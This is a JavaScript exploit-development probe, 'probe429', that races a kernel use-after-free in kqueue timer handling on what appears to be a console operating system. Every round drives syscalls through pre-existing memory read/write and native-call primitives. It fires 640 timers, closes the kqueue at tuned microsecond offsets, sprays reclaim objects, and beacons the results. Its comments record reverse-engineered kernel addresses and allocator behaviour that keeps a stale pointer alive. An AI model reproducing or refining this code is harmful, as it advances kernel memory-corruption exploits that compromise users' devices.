// probe429 — four close offsets in one boot, K = M = 640.
//
// probe428 measured the worker directly: polling kqA at arm_end+4 ms returned
// n=640, i.e. the whole burst fired and the single SceFastTaskq worker drained
// it within ~2 ms of the common expiry. probe427 closed at +4 ms, so it closed
// after the queue was already empty. The UAF close must land in the narrow
// window just after the burst.
//
// The exact window depends on a_true, which varies per boot. Instead of
// guessing once per boot, this probe runs four independent victims in the same
// boot with close offsets +50 us, +150 us, +300 us, +600 us after the last
// scheduled expiry (EXTRA=2 ms). Each victim has its own kqueue, its own armD
// (M=640 so it reclaims every freed hook/knote 1:1), and its own poll.
//
// Static confirmations for this build:
//   - attach malloc is malloc(0x68, M_KQUEUE, 0x2) = M_WAITOK only, no M_ZERO,
//     so the queued task's next pointer at hook+0x48 survives reclaim.
//   - worker 0x806f3860 pre-advances the queue head (0x806f38d8) before the
//     call, so reclaiming a queued node does not truncate the traversal.
//
// Rounds: 0 create A0..A3 | 1 create D0..D3 | 2..5 close offsets | 6 poll all
//         7 summary
const SYS = { kqueue: 362, kevent: 363, close: 6, nanosleep: 240 };
const K = 640, ARM_D = 640;
const A_GUESS_NS = 3200;
const EXTRA_NS = 2000000;
const P429_OFF = [50000, 150000, 300000, 600000];
let ch = 0, tsArr = 0, chOri = 0, tsLong = 0;
let sleepWake = 0, sleep500 = 0, tsZero = 0;
let kqA = [], kqD = [];
let P429_RES = [];
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(ARM_D * 0x20);
  tsLong = malloc(16);
  sleepWake = malloc(16); sleep500 = malloc(16); tsZero = malloc(16);
  write64(sleep500, 0n); write64(sleep500 + 8, 500000000n);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) {
    const c = [];
    for (let i = 0; i < 4; i++) c.push({ rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 1) {
    const c = [];
    for (let i = 0; i < 4; i++) c.push({ rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R >= 2 && R <= 5) {
    const j = R - 2;
    for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(EXTRA_NS + (K - 1 - i) * A_GUESS_NS));
    fillkev(ch, K, 0x1000, 0);
    for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
    fillkev(chOri, ARM_D, 0x7000, tsLong);
    write64(sleepWake, 0n);
    write64(sleepWake + 8, BigInt(EXTRA_NS + P429_OFF[j]));
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA[j], ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleepWake, 0], tag: 'waitA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA[j]], tag: 'closeA' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD[j], chOri, ARM_D, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 6) {
    const c = [];
    for (let i = 0; i < 4; i++) c.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD[i], 0, 0, ch, K, tsZero], tag: 'pollD' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { for (let i = 0; i < 4; i++) kqA[i] = num(v[1 + i]); return false; }
  if (R === 1) { for (let i = 0; i < 4; i++) kqD[i] = num(v[1 + i]); return false; }
  if (R >= 2 && R <= 5) {
    const j = R - 2;
    P429_RES[j] = { arm: num(v[1]), wait: num(v[2]), cls: num(v[3]), armD: num(v[4]) };
    beacon('P429C' + j, `off=${P429_OFF[j]}|arm=${P429_RES[j].arm}|wait=${P429_RES[j].wait}|close=${P429_RES[j].cls}|armD=${P429_RES[j].armD}`);
    return false;
  }
  if (R === 6) {
    for (let i = 0; i < 4; i++) P429_RES[i].n = num(v[1 + i]);
    return false;
  }
  beacon('P429', `kqA=${kqA.join(',')}|kqD=${kqD.join(',')}|K=${K}|M=${ARM_D}|` +
    P429_RES.map((r, i) => `o${P429_OFF[i]}=${r.arm},${r.wait},${r.cls},${r.armD},${r.n}`).join('|'));
  return false;
}
function poc_finish() {}
